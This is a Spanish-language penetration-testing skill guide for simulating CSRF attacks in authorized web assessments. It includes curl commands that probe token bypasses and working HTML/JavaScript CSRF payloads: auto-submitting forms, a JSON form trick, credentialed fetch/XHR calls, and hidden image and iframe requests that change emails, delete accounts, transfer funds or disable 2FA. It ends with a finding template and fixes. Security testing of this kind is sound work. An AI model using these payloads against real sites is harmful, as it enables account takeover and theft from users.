---
name: performing-csrf-attack-simulation
description: Pruebas de aplicaciones web para detectar vulnerabilidades de falsificación de solicitudes entre sitios (CSRF)
  mediante la creación de solicitudes falsificadas que aprovechan sesiones de usuarios autenticados durante
  evaluaciones de seguridad autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- penetration-testing
- csrf
- owasp
- web-security
- session-management
- burpsuite
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
---

# Simulación de ataques CSRF

## Cuándo utilizarlo

- Durante pruebas de penetración autorizadas de aplicaciones web para identificar acciones que cambian el estado y son vulnerables a CSRF
- Al probar la eficacia de las implementaciones de tokens anti-CSRF
- Para validar la aplicación del atributo de cookie SameSite en distintos navegadores
- Al evaluar aplicaciones que realizan operaciones sensibles (cambio de contraseña, transferencia de fondos, modificación de configuración)
- Durante auditorías de seguridad de mecanismos personalizados de autenticación y gestión de sesiones

## Requisitos previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **Burp Suite Professional**: Con funcionalidad de generación de PoC de CSRF
- **Servidor web**: Servidor HTTP local para alojar páginas PoC de CSRF (Python `http.server`)
- **Dos navegadores**: Uno autenticado como víctima y otro como atacante
- **Aplicación objetivo**: Sesi?n autenticada con credenciales de prueba válidas
- **Conocimientos de HTML/JavaScript**: Para crear cargas útiles CSRF personalizadas


> **Aviso legal:** Esta habilidad es únicamente para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no son de su propiedad o para los que no tiene permiso escrito para realizar pruebas es ilegal y puede infringir las leyes de fraude informático.

## Flujo de trabajo

### Paso 1: Identificar solicitudes que cambian el estado

Navegue por la aplicación e identifique todas las solicitudes POST/PUT/DELETE que modifiquen el estado del servidor.

```
# In Burp Suite, review Proxy > HTTP History
# Filter for POST/PUT/DELETE methods
# Focus on actions like:
# - Password/email change
# - Fund/money transfers
# - Account settings modifications
# - Adding/removing users or permissions
# - Creating/deleting resources
# - Toggling security features (2FA disable)

# Example state-changing request captured in Burp:
POST /api/account/change-email HTTP/1.1
Host: target.example.com
Cookie: session=abc123def456
Content-Type: application/x-www-form-urlencoded

email=newemail@example.com

# Check for anti-CSRF protections:
# - CSRF tokens in form fields or headers
# - Custom headers (X-CSRF-Token, X-Requested-With)
# - SameSite cookie attribute
# - Referer/Origin header validation
```


### Paso 2: Analizar la implementación del token anti-CSRF

Pruebe la solidez y la aplicación de las protecciones CSRF presentes.

```bash
# Check if CSRF token is present
curl -s -b "session=abc123" \
  "https://target.example.com/account/settings" | \
  grep -i "csrf\|token\|_token"

# Test 1: Remove the CSRF token entirely
curl -s -X POST \
  -b "session=abc123" \
  -d "email=test@evil.com" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"

# Test 2: Send empty CSRF token
curl -s -X POST \
  -b "session=abc123" \
  -d "email=test@evil.com&csrf_token=" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"

# Test 3: Use a random/invalid CSRF token
curl -s -X POST \
  -b "session=abc123" \
  -d "email=test@evil.com&csrf_token=AAAAAAAAAA" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"

# Test 4: Reuse an expired/old CSRF token
curl -s -X POST \
  -b "session=abc123" \
  -d "email=test@evil.com&csrf_token=previously_captured_token" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"

# Test 5: Use User B's CSRF token with User A's session
curl -s -X POST \
  -b "session=user_a_session" \
  -d "email=test@evil.com&csrf_token=user_b_csrf_token" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"
```


### Paso 3: Comprobar las protecciones de cookies y encabezados SameSite

Verifique las defensas CSRF a nivel del navegador y basadas en encabezados.

```bash
# Check SameSite attribute on session cookies
curl -s -I "https://target.example.com/login" | grep -i "set-cookie"
# Look for: SameSite=Strict, SameSite=Lax, or SameSite=None

# SameSite=Lax allows CSRF on top-level GET navigations
# SameSite=None; Secure allows cross-site requests
# No SameSite attribute: browser defaults to Lax (modern browsers)

# Check for Origin/Referer header validation
# Send request with no Referer
curl -s -X POST \
  -b "session=abc123" \
  -H "Referer: " \
  -d "email=test@evil.com&csrf_token=valid_token" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"

# Send request with evil Referer
curl -s -X POST \
  -b "session=abc123" \
  -H "Referer: https://evil.example.com/attack" \
  -d "email=test@evil.com&csrf_token=valid_token" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"

# Send request with spoofed Origin
curl -s -X POST \
  -b "session=abc123" \
  -H "Origin: https://evil.example.com" \
  -d "email=test@evil.com" \
  "https://target.example.com/api/account/change-email" \
  -w "%{http_code}"
```


### Paso 4: Generar una prueba de concepto de CSRF con Burp Suite

Utilice el generador de PoC de CSRF integrado en Burp para realizar pruebas rápidas.

```
# In Burp Suite:
# 1. Right-click the target request in Proxy > HTTP History
# 2. Select "Engagement tools" > "Generate CSRF PoC"
# 3. Click "Test in browser" to validate the PoC

# Burp generates HTML like:
```


```html
<!-- Auto-submitting CSRF PoC for form-encoded POST -->
<html>
  <body>
    <h1>Loading...</h1>
    <form action="https://target.example.com/api/account/change-email"
          method="POST" id="csrf-form">
      <input type="hidden" name="email" value="attacker@evil.com" />
    </form>
    <script>
      document.getElementById('csrf-form').submit();
    </script>
  </body>
</html>
```


### Paso 5: Crear cargas útiles CSRF avanzadas

Para API JSON y otros tipos de contenido no estándar, utilice técnicas avanzadas.

```html
<!-- CSRF for JSON API using form with enctype -->
<html>
  <body>
    <form action="https://target.example.com/api/account/change-email"
          method="POST"
          enctype="text/plain"
          id="csrf-form">
      <input type="hidden"
             name='{"email":"attacker@evil.com","ignore":"'
             value='"}' />
    </form>
    <script>
      document.getElementById('csrf-form').submit();
    </script>
  </body>
</html>

<!-- CSRF via XMLHttpRequest (requires permissive CORS) -->
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.example.com/api/account/change-email", true);
xhr.setRequestHeader("Content-Type", "application/json");
xhr.withCredentials = true;
xhr.send(JSON.stringify({"email": "attacker@evil.com"}));
</script>

<!-- CSRF via fetch API -->
<script>
fetch("https://target.example.com/api/account/change-email", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type": "application/x-www-form-urlencoded"},
  body: "email=attacker@evil.com"
});
</script>

<!-- CSRF via image tag (GET-based state change) -->
<img src="https://target.example.com/api/account/delete?confirm=true"
     style="display:none" />

<!-- Multi-step CSRF with iframe -->
<iframe style="display:none" name="csrf-frame"></iframe>
<form action="https://target.example.com/api/transfer"
      method="POST" target="csrf-frame" id="csrf-form">
  <input type="hidden" name="to_account" value="attacker-account" />
  <input type="hidden" name="amount" value="1000" />
</form>
<script>document.getElementById('csrf-form').submit();</script>
```


### Paso 6: Probar y validar el ataque CSRF

Aloje la PoC y confirme que la explotación se realiza correctamente.

```bash
# Start a local web server to host the CSRF PoC
cd /tmp/csrf-poc
python3 -m http.server 8888

# PoC file structure:
# /tmp/csrf-poc/
#   index.html          <- CSRF PoC page
#   change-email.html   <- Email change CSRF
#   transfer.html       <- Fund transfer CSRF

# Testing steps:
# 1. Log in to target as victim user in Browser A
# 2. Open http://localhost:8888/change-email.html in Browser A
# 3. Check if the email was changed without victim's consent
# 4. Verify the state change in the application

# For SameSite=Lax bypass via top-level navigation:
# Use GET-based CSRF with window.open or anchor tag
```


```html
<!-- SameSite=Lax bypass using top-level navigation -->
<html>
  <body>
    <a href="https://target.example.com/api/settings?action=disable_2fa"
       id="csrf-link">Click here for a prize!</a>
    <script>
      // Automatic click via social engineering context
      // SameSite=Lax allows cookies on top-level GET navigations
    </script>
  </body>
</html>
```


## Conceptos clave

| Concepto | Descripción |
|---------|-------------|
| **CSRF** | Ataque que engaña al navegador de un usuario autenticado para que realice solicitudes no deseadas a un sitio vulnerable |
| **Token anti-CSRF** | Valor único e impredecible vinculado a la sesión del usuario que debe incluirse en las solicitudes que cambian el estado |
| **Cookie SameSite** | Atributo del navegador (Strict, Lax, None) que controla cuándo se envían las cookies en solicitudes entre sitios |
| **Encabezado Origin** | Encabezado HTTP que indica el origen de la solicitud y se utiliza para validar CSRF |
| **Encabezado Referer** | Encabezado HTTP que contiene la URL de la página de referencia y que a veces se utiliza para comprobaciones CSRF |
| **Cookie de doble envío** | Defensa CSRF que compara el valor de una cookie con el valor de un parámetro de solicitud |
| **Patrón de token sincronizador** | El servidor genera y valida un token único por sesión o por solicitud |

## Herramientas y sistemas

| Herramienta | Propósito |
|------|---------|
| **Burp Suite Professional** | Generador de PoC de CSRF y análisis de solicitudes |
| **OWASP ZAP** | Detección de tokens anti-CSRF y pruebas CSRF |
| **XSRFProbe** | Escáner automatizado de vulnerabilidades CSRF (`pip install xsrfprobe`) |
| **Python http.server** | Servidor web local para alojar páginas PoC de CSRF |
| **Browser DevTools** | Inspección de cookies, atributos SameSite y solicitudes de red |
| **CSRFTester (OWASP)** | Herramienta heredada para crear y probar ataques CSRF |

## Escenarios comunes

### Escenario 1: Cambio de correo electrúnico sin token CSRF
El formulario de cambio de correo electrúnico no incluye un token CSRF. Un atacante aloja una página que envía automáticamente un formulario para cambiar el correo de la víctima por la dirección del atacante, lo que permite tomar el control de la cuenta mediante el restablecimiento de contraseña.

### Escenario 2: Transferencia de fondos con omisión del token
La aplicación bancaria tiene tokens CSRF, pero no los valida si el parámetro se omite por completo. Eliminar el campo `csrf_token` del formulario de transferencia permite transferir fondos entre sitios.

### Escenario 3: CSRF en una API JSON mediante manipulación de Content-Type
Un endpoint de API JSON no requiere un encabezado personalizado. Mediante `enctype="text/plain"` en un formulario HTML, el atacante crea un cuerpo JSON válido que cambia la configuración de la cuenta de la víctima.

### Escenario 4: Omisión de SameSite=Lax al cambiar el estado mediante GET
Una página de configuración cambia el estado mediante una solicitud GET (`/settings?disable_2fa=true`). Como `SameSite=Lax` permite cookies en navegaciones GET de nivel superior, enlazar a la víctima con esta URL deshabilita su 2FA.

## Formato de salida

```
## CSRF Vulnerability Finding

**Vulnerability**: Cross-Site Request Forgery (Email Change)
**Severity**: High (CVSS 8.0)
**Location**: POST /api/account/change-email
**OWASP Category**: A01:2021 - Broken Access Control

### Reproduction Steps
1. Authenticate as victim at https://target.example.com
2. Host the following HTML on an attacker-controlled server
3. Trick victim into visiting the attacker page while authenticated
4. The victim's email is changed to attacker@evil.com without consent

### Anti-CSRF Defenses Tested
| Defense | Present | Enforced |
|---------|---------|----------|
| CSRF Token | No | N/A |
| SameSite Cookie | Lax | Partial (GET bypass) |
| Origin Validation | No | N/A |
| Referer Validation | No | N/A |
| Custom Header Required | No | N/A |

### Impact
- Account takeover via email change + password reset chain
- Unauthorized fund transfers
- Settings modification (2FA disable, notification change)

### Recommendation
1. Implement synchronizer token pattern (anti-CSRF tokens) for all state-changing requests
2. Set SameSite=Strict on session cookies where possible
3. Validate Origin and Referer headers as defense-in-depth
4. Require re-authentication for sensitive operations (password change, fund transfer)
5. Use custom request headers (X-Requested-With) for AJAX endpoints
```

